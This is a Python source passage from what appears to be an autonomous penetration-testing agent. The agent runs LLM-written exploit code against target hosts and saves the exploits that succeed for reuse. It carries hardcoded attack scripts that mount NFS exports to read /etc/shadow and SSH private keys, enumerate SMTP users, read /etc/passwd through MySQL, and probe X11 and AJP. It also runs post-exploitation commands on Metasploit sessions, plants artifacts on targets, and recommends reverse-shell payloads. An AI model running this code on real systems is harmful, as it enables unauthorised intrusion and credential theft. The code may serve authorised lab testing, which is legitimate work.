                'status: success', 'access: shell', 'access: root', 'uid=',
                'shell obtained', 'command execution', 'rce confirmed',
                'exploit:', 'connected', 'authenticated', 'logged in',
                'root@', 'www-data', 'postgres@', 'mysql@'
            ]
            
            got_shell = any(indicator in output.lower() for indicator in success_indicators)
            
            # Also check for file read success (Ghostcat, etc.)
            file_read_success = any(x in output for x in [
                '<?xml', '<web-app', 'WEB-INF', '/etc/passwd', 'root:x:0:0',
                'password=', 'jdbc:', 'database'
            ])
            
            if result.get('success') or got_shell or file_read_success:
                if got_shell or file_read_success:
                    print(f"    ✅ LLM exploit achieved {'command execution' if got_shell else 'file read'}!")
                    
                    # Save successful exploit to skill library
                    self.tool_manager.add_skill(
                        service_signature=service_sig,
                        skill_type='llm_generated',
                        code=code,
                        port=port,
                        success=True
                    )
                    
                    # Add to RAG for future use
                    self.rag_manager.add_exploit(
                        service=service_sig,
                        port=port,
                        code=code,
                        success=True
                    )
                    
                    return {
                        'success': True,
                        'status': 'success',
                        'output': output,
                        'session_id': None,  # LLM exploits don't create MSF sessions
                        'session_type': 'llm_shell' if got_shell else 'llm_file_read',
                        'exploit_method': 'llm_fallback',
                        'module': f'llm_generated_{service_type}',
                        'is_exploited': got_shell,  # Only true RCE counts as exploited
                        'timestamp': datetime.now().isoformat()
                    }
                else:
                    print(f"    ℹ️  LLM code ran but no shell confirmed")
            else:
                # Print actual output for debugging
                error_msg = result.get('error', '')
                status = result.get('status', 'unknown')
                if output:
                    # Show first 200 chars of output for debugging
                    preview = output[:200].replace('\n', ' ')
                    print(f"    ⚠️  LLM exploit status={status}: {preview}...")
                else:
                    print(f"    ⚠️  LLM exploit failed: {error_msg or status}")
            
            # LLM failed - try hardcoded exploit as final fallback
            if not use_hardcoded_first:
                hardcoded_code = self._get_hardcoded_exploit(service_type, target_ip, port, credentials)
                if hardcoded_code:
                    print(f"    📦 LLM failed, trying hardcoded {service_type} exploit...")
                    result = self.executor.execute(hardcoded_code, target_ip, port)
                    output = result.get('output', '')
                    
                    success_indicators = ['status: success', 'uid=', 'root:', '/etc/passwd', 
                                          'shell obtained', 'connected', 'authenticated']
                    got_success = any(ind in output.lower() for ind in success_indicators)
                    
                    if result.get('success') or got_success:
                        print(f"    ✅ Hardcoded {service_type} exploit succeeded!")
                        return {
                            'success': True,
                            'status': 'success', 
                            'output': output,
                            'session_id': None,
                            'session_type': 'hardcoded_exploit',
                            'exploit_method': 'hardcoded_fallback',
                            'module': f'hardcoded_{service_type}',
                            'is_exploited': True,
                            'timestamp': datetime.now().isoformat()
                        }
            
            return None
            
        except Exception as e:
            print(f"    ❌ LLM fallback error: {e}")
            return None
    
    def _extract_python_code(self, raw_output: str) -> str:
        """
        Extract actual Python code from LLM output that may contain
        chain-of-thought reasoning or other text.
        
        Strategies:
        1. Look for ```python code blocks
        2. Find where code starts (import, #!/usr/bin, def, class)
        3. Strip any </think> or similar tags
        
        Args:
            raw_output: Raw LLM output text
            
        Returns:
            Extracted Python code or empty string if not found
        """
        import re
        
        # Strategy 1: Look for markdown code blocks
        code_block_patterns = [
            r'```python\s*(.*?)```',
            r'```py\s*(.*?)```',
            r'```\s*(import.*?)```',
        ]
        
        for pattern in code_block_patterns:
            match = re.search(pattern, raw_output, re.DOTALL | re.IGNORECASE)
            if match:
                code = match.group(1).strip()
                if code and ('import' in code or 'def ' in code):
                    return code
        
        # Strategy 2: Find where Python code starts
        # Look for common code start patterns
        code_start_patterns = [
            r'(#!/usr/bin.*)',           # Shebang
            r'(import\s+\w+)',           # import statement
            r'(from\s+\w+\s+import)',    # from X import Y
        ]
        
        code_start_idx = None
        for pattern in code_start_patterns:
            match = re.search(pattern, raw_output)
            if match:
                idx = match.start()
                if code_start_idx is None or idx < code_start_idx:
                    code_start_idx = idx
        
        if code_start_idx is not None:
            code = raw_output[code_start_idx:]
            
            # Remove any trailing non-code text (often after </think> or similar)
            # Stop at lines that look like prose/explanation
            lines = code.split('\n')
            code_lines = []
            in_code = True
            
            for line in lines:
                stripped = line.strip()
                
                # Skip empty lines in code
                if not stripped:
                    code_lines.append(line)
                    continue
                
                # Detect end of code (prose-like patterns)
                prose_indicators = [
                    stripped.startswith(('I ', 'So ', 'Wait', 'Okay', 'Let me', 
                                         'That', 'This ', 'Note:', 'Remember')),
                    '</think>' in stripped,
                    '**' in stripped,  # Markdown bold
                    stripped.startswith('##'),  # Markdown header
                ]
                
                if any(prose_indicators):
                    break
                
                # Check if line looks like valid Python
                is_python_like = any([
                    stripped.startswith(('import ', 'from ', 'def ', 'class ',
                                         'if ', 'for ', 'while ', 'try:', 'except',
                                         'return ', 'print(', '#', 'with ',
                                         '    ', '\t', 'elif ', 'else:')),
                    '=' in stripped,
                    stripped.startswith((')', ']', '}')),
                    stripped.endswith((':',)),
                    re.match(r'^[a-z_]\w*\s*[=(]', stripped),  # Variable assignment or function call
                ])
                
                if is_python_like or stripped.startswith('"') or stripped.startswith("'"):
                    code_lines.append(line)
                elif in_code and line.startswith((' ', '\t')):
                    # Indented continuation
                    code_lines.append(line)
                else:
                    # Might be end of code
                    break
            
            return '\n'.join(code_lines).strip()
        
        return ""
    
    def _validate_python_syntax(self, code: str) -> Optional[str]:
        """
        Validate Python code syntax.
        
        Args:
            code: Python code to validate
            
        Returns:
            Error message if syntax error, None if valid
        """
        try:
            import ast
            ast.parse(code)
            return None
        except SyntaxError as e:
            return f"Line {e.lineno}: {e.msg}"
    
    def _fix_common_code_issues(self, code: str, error: str) -> Optional[str]:
        """
        Attempt to fix common LLM code generation issues.
        
        Args:
            code: The broken Python code
            error: The error message
            
        Returns:
            Fixed code if successful, None if cannot fix
        """
        lines = code.split('\n')
        
        # Fix 1: Missing imports
        needs_socket = 'socket.' in code and 'import socket' not in code
        needs_subprocess = 'subprocess.' in code and 'import subprocess' not in code
        needs_os = 'os.' in code and 'import os' not in code
        
        if needs_socket or needs_subprocess or needs_os:
            imports = []
            if needs_socket:
                imports.append('import socket')
            if needs_subprocess:
                imports.append('import subprocess')
            if needs_os:
                imports.append('import os')
            code = '\n'.join(imports) + '\n' + code
        
        # Fix 2: Undefined variable errors (common in LLM code)
        # If 's' is used but not defined, add socket creation
        if "'s' is not defined" in error.lower() or "name 's' is not defined" in error.lower():
            if 'socket' in code:
                # Find where 's' is first used and add definition before it
                for i, line in enumerate(lines):
                    if 's.' in line or 's =' in line:
                        if 'socket.socket' not in '\n'.join(lines[:i]):
                            lines.insert(i, "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)")
                            lines.insert(i+1, "s.settimeout(10)")
                            break
                code = '\n'.join(lines)
        
        # Fix 3: Incomplete try blocks
        if 'try:' in code and 'except' not in code:
            code = code.rstrip() + '\nexcept Exception as e:\n    print(f"ERROR: {e}")\n    print("STATUS: FAILED")'
        
        # Fix 4: Missing main code (just function definitions)
        if code.strip().startswith('def ') and 'if __name__' not in code:
            # Extract function name and call it
            import re
            match = re.search(r'def\s+(\w+)\s*\(', code)
            if match:
                func_name = match.group(1)
                # Check if function is called anywhere
                if f'{func_name}(' not in code.split('def ', 1)[-1]:
                    code = code.rstrip() + f'\n\n# Execute\n{func_name}()'
        
        # Validate the fixed code
        try:
            import ast
            ast.parse(code)
            return code
        except SyntaxError:
            return None
    
    def _get_hardcoded_exploit(self, service_type: str, target_ip: str, port: int, 
                               credentials: str) -> Optional[str]:
        """
        Get hardcoded exploit code for common services.
        These are more reliable than LLM-generated code.
        """
        # Parse credentials
        username = "root"
        password = ""
        if credentials and ':' in credentials:
            parts = credentials.split(':', 1)
            username = parts[0]
            password = parts[1] if len(parts) > 1 else ""
        
        exploits = {
            'nfs': f'''import subprocess
import os
import tempfile

target_ip = "{target_ip}"
mount_point = tempfile.mkdtemp(prefix="nfs_")

try:
    # Get NFS exports
    result = subprocess.run(["showmount", "-e", target_ip], capture_output=True, text=True, timeout=30)
    print(f"EXPLOIT: NFS share enumeration")
    print(f"OUTPUT: {{result.stdout}}")
    
    if result.returncode == 0 and "/" in result.stdout:
        exports = [line.split()[0] for line in result.stdout.strip().split("\\n")[1:] if line]
        for export in exports:
            print(f"COMMAND: mount -t nfs {{target_ip}}:{{export}} {{mount_point}}")
            mount_result = subprocess.run(
                ["mount", "-t", "nfs", f"{{target_ip}}:{{export}}", mount_point],
                capture_output=True, text=True, timeout=30
            )
            if mount_result.returncode == 0:
                print(f"EXPLOIT: Mounted {{export}}")
                for sensitive in ["/etc/passwd", "/etc/shadow", "/root/.ssh/id_rsa"]:
                    path = mount_point + sensitive
                    if os.path.exists(path) and os.path.isfile(path):
                        with open(path, 'r') as f:
                            content = f.read()[:500]
                        print(f"FILE: {{sensitive}}")
                        print(content)
                print("ACCESS: file_read")
                print("STATUS: SUCCESS")
                subprocess.run(["umount", mount_point], timeout=10)
                break
        else:
            print("STATUS: FAILED")
    else:
        print("STATUS: FAILED")
except Exception as e:
    print(f"ERROR: {{e}}")
    print("STATUS: FAILED")
''',
            'smtp': f'''import socket

target_ip = "{target_ip}"
port = {port}

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    s.connect((target_ip, port))
    
    banner = s.recv(1024).decode('utf-8', errors='ignore')
    print(f"BANNER: {{banner}}")
    
    users = ['root', 'admin', 'mail', 'postmaster', 'www-data']
    found_users = []
    
    for user in users:
        s.send(f"VRFY {{user}}\\r\\n".encode())
        response = s.recv(1024).decode('utf-8', errors='ignore')
        if '250' in response or '252' in response:
            found_users.append(user)
            print(f"VRFY: {{user}} exists")
    
    s.send(b"QUIT\\r\\n")
    s.close()
    
    if found_users:
        print(f"EXPLOIT: SMTP user enumeration")
        print(f"CREDENTIALS: {{','.join(found_users)}}:(enumerated)")
        print("ACCESS: user_enum")
        print("STATUS: SUCCESS")
    else:
        print("STATUS: FAILED")
except Exception as e:
    print(f"ERROR: {{e}}")
    print("STATUS: FAILED")
''',
            'x11': f'''import subprocess
import os

target_ip = "{target_ip}"
display = f"{{target_ip}}:0"
os.environ['DISPLAY'] = display

try:
    result = subprocess.run(["xdpyinfo", "-display", display], 
                          capture_output=True, text=True, timeout=10)
    
    if result.returncode == 0:
        print(f"EXPLOIT: X11 display accessible")
        print(result.stdout[:500])
        print("ACCESS: display_info")
        print("STATUS: SUCCESS")
    else:
        print("STATUS: FAILED")
except Exception as e:
    print(f"ERROR: {{e}}")
    print("STATUS: FAILED")
''',
            'mysql': f'''import subprocess

target_ip = "{target_ip}"
port = {port}
username = "{username}"
password = "{password}"

try:
    cmd_base = f"mysql -h {{target_ip}} -P {{port}} -u {{username}}"
    if password:
        cmd_base += f" -p{{password}}"
    
    queries = [
        ("SELECT version()", "version"),
        ("SELECT user()", "current_user"),
        ("SELECT LOAD_FILE('/etc/passwd')", "passwd_read"),
    ]
    
    success = False
    for query, desc in queries:
        cmd = f"{{cmd_base}} -e \\"{{query}}\\" 2>/dev/null"
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        if result.returncode == 0 and result.stdout.strip():
            print(f"QUERY: {{desc}}")
            print(result.stdout[:300])
            success = True
            if 'root:' in result.stdout:
                print("EXPLOIT: MySQL file read")
                print("ACCESS: file_read")
                print("STATUS: SUCCESS")
                break
    
    if success:
        print("EXPLOIT: MySQL authenticated access")
        print(f"CREDENTIALS: {{username}}:{{password}}")
        print("ACCESS: db_access")
        print("STATUS: SUCCESS")
    else:
        print("STATUS: FAILED")
except Exception as e:
    print(f"ERROR: {{e}}")
    print("STATUS: FAILED")
''',
            'rpc': f'''import subprocess

target_ip = "{target_ip}"

try:
    result = subprocess.run(["rpcinfo", "-p", target_ip], 
                          capture_output=True, text=True, timeout=30)
    
    if result.returncode == 0:
        print("EXPLOIT: RPC service enumeration")
        print(result.stdout)
        print("ACCESS: rpc_enum")
        print("STATUS: SUCCESS")
    else:
        print("STATUS: FAILED")
except Exception as e:
    print(f"ERROR: {{e}}")
    print("STATUS: FAILED")
''',
            'ajp': f'''import socket

target_ip = "{target_ip}"
port = {port}

try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)
    sock.connect((target_ip, port))
    
    # AJP ping
    sock.send(b"\\x12\\x34\\x00\\x01\\x0a")
    response = sock.recv(4096)
    sock.close()
    
    print("EXPLOIT: AJP port accessible")
    print(f"RESPONSE: {{response[:100]}}")
    print("ACCESS: ajp_access")
    print("STATUS: SUCCESS")
except Exception as e:
    print(f"ERROR: {{e}}")
    print("STATUS: FAILED")
'''
        }
        
        return exploits.get(service_type)
    
    def _get_local_ip(self, target_ip: Optional[str] = None) -> str:
        """
        Get local IP address for reverse payloads.
        
        Strategy:
        1. If target_ip provided, connect to it to find correct interface
        2. Otherwise use external IP (8.8.8.8) to find default interface
        
        Args:
            target_ip: Optional target IP to determine correct routing interface
            
        Returns:
            Local IP address string
        """
        import socket
        try:
            # Prefer connecting to target to get correct interface/route
            if target_ip:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.connect((target_ip, 1))  # Port doesn't matter for UDP
                    local_ip = s.getsockname()[0]
                    s.close()
                    print(f"    💡 Using LHOST: {local_ip} (routed to {target_ip})")
                    return local_ip
                except Exception:
                    pass  # Fall through to default method
            
            # Fallback: use default route via external IP
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
            
            print(f"    💡 Using LHOST: {local_ip} (default route)")
            return local_ip
        except Exception as e:
            print(f"    ⚠️  Could not determine local IP, using 127.0.0.1: {e}")
            return "127.0.0.1"
    
    def _collect_msf_session_evidence(self, session_id: str, target_ip: str = "unknown") -> str:
        """
        Collect evidence from an active MSF session.
        
        Args:
            session_id: The Metasploit session ID
            target_ip: Target IP address for proof generation
            
        Returns:
            Formatted evidence string
        """
        if not self.msf_wrapper:
            return ""
        
        try:
            # Get session type to determine best commands
            session_list = self.msf_wrapper.client.sessions.list if self.msf_wrapper and self.msf_wrapper.client else {}
            session_info = session_list.get(session_id, {})
            session_type = session_info.get('type', 'unknown')
            
            evidence = f"\n=== POST-EXPLOITATION EVIDENCE (Session Type: {session_type}) ===\n"
            
            # Choose commands based on session type
            if session_type == 'meterpreter':
                # Use Meterpreter-friendly commands (will be translated internally)
                commands = ["whoami", "id", "uname -a", "pwd", "hostname", "cat /etc/passwd | head -5"]
            else:
                # Standard shell commands
                commands = ["whoami", "id", "uname -a", "pwd", "hostname", "cat /etc/passwd | head -5"]
            
            # Generate comprehensive proof-of-exploitation commands
            print(f"    🎯 Creating proof-of-exploitation artifacts on target...")
            proof_commands, proof_locations = ProofGenerator.generate_proof_commands(session_id, target_ip)
            commands.extend(proof_commands)
            
            results = self.msf_wrapper.interact_with_session(session_id, commands)
            
            # Check if we got any real output
            has_valid_output = False
            
            for cmd, output in results.items():
                evidence += f"\n$ {cmd}\n{output}\n"
                
                # Check if this is real output (not error or no-output)
                if output and not output.startswith("[Error:") and output != "[No output]":
                    has_valid_output = True
            
            evidence += "=== END EVIDENCE ===\n"
            
            # Validate proof artifacts
            validation = ProofValidator.validate_proof_results(results)
            validation_summary = ProofValidator.generate_validation_summary(validation)
            evidence += validation_summary
            
            # Add warning if no valid output
            if not has_valid_output:
                warning = "\n⚠️  WARNING: No valid output collected from session!\n"
                warning += "This may indicate:\n"
                warning += "  • Session type doesn't support interactive commands (e.g., cmd/unix/interact)\n"
                warning += "  • Session died before commands could execute\n"
                warning += "  • Incompatible payload type for post-exploitation\n"
                warning += "\n💡 TIP: Use reverse_bash or reverse_netcat payloads for full shell access\n"
                evidence = warning + evidence
                print(warning)
            else:
                # Generate verification guide
                verification_guide = ProofGenerator.generate_verification_guide(proof_locations, target_ip)
                evidence += verification_guide
                
                # Print validation results
                successful_proofs = sum(validation.values())
                total_proofs = len(validation)
                print(f"    🎯 PROOF ARTIFACTS: {successful_proofs}/{total_proofs} successfully created")
                
                if successful_proofs > 0:
                    print(f"    ✅ EXPLOITATION VERIFIED: Artifacts created on target!")
                    print(f"    💡 Manual verification guide saved in evidence file")
                else:
                    print(f"    ⚠️  No artifacts created (limited permissions?)")
            
            # Save evidence to file
            evidence_dir = Path("data/agent_results/evidence")
            evidence_dir.mkdir(parents=True, exist_ok=True)
            
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            evidence_file = evidence_dir / f"msf_session_{session_id}_{timestamp}.txt"
            
            with open(evidence_file, 'w') as f:
                f.write(f"MSF Session: {session_id}\n")
                f.write(f"Timestamp: {datetime.now().isoformat()}\n")
                f.write(evidence)
            
            print(f"    📁 Evidence saved: {evidence_file}")
            
            # Return evidence with validity flag
            if has_valid_output:
                return evidence
            else:
                return f"[Warning: Session created but no valid command output collected]\n{evidence}"
            
        except Exception as e:
            return f"\n[Evidence collection failed: {e}]\n"

    def _generate_report(self, results: List[Dict]):
        """
        DEPRECATED: Use report_generator.generate_agent_report() instead.
        Kept for backward compatibility.
        """
        logger.warning("_generate_report is deprecated. Use ReportGenerator instead.")
        report_path = Path("data/agent_results") / f"smart_triage_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(report_path, 'w') as f:
            json.dump(results, f, indent=2)
        print(f"📄 Report saved to {report_path}")

if __name__ == "__main__":
    # Example usage
    agent = SmartTriageAgent()
    # agent.run("data/processed/ms2_classified.json")
